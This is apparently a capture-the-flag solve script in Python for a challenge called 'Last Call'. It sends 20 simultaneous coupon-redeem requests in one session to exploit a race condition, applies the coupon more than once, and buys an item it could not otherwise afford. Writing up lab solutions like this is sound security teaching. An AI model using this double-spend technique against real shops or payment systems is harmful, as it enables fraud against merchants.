#!/usr/bin/env python3
"""Challenge 3 — Last Call (race condition). Usage: python solve.py http://host:port"""
import sys
import json
import http.cookiejar
import urllib.request
import threading

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8080"

# One shared cookie jar => one session (one wallet, one coupon).
cj = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))


def get(path):
    return opener.open(urllib.request.Request(BASE + path), timeout=10).read().decode()


def post(path, data=None):
    body = json.dumps(data).encode() if data is not None else b""
    req = urllib.request.Request(BASE + path, data=body, method="POST")
    if data is not None:
        req.add_header("Content-Type", "application/json")
    return opener.open(req, timeout=10).read().decode()


# 1) establish a session (the server issues the sid cookie when you open the shop)
get("/shop")

# 2) fire many redeem requests at once — win the TOCTOU to apply the coupon twice
N = 20
results = []
def hit():
    try: results.append(post("/redeem", {"code": "LAUNCH100"}))
    except Exception as e: results.append(str(e))

threads = [threading.Thread(target=hit) for _ in range(N)]
for t in threads: t.start()
for t in threads: t.join()

applied = sum(1 for r in results if "Coupon applied" in r)
print(f"[*] coupon applied {applied} time(s) across {N} parallel requests")

# 3) buy the Sidi Bou Saïd postcard (150 credits)
out = post("/buy", {"id": "sidi-bou-said"})
print("[+]", json.loads(out).get("message"))
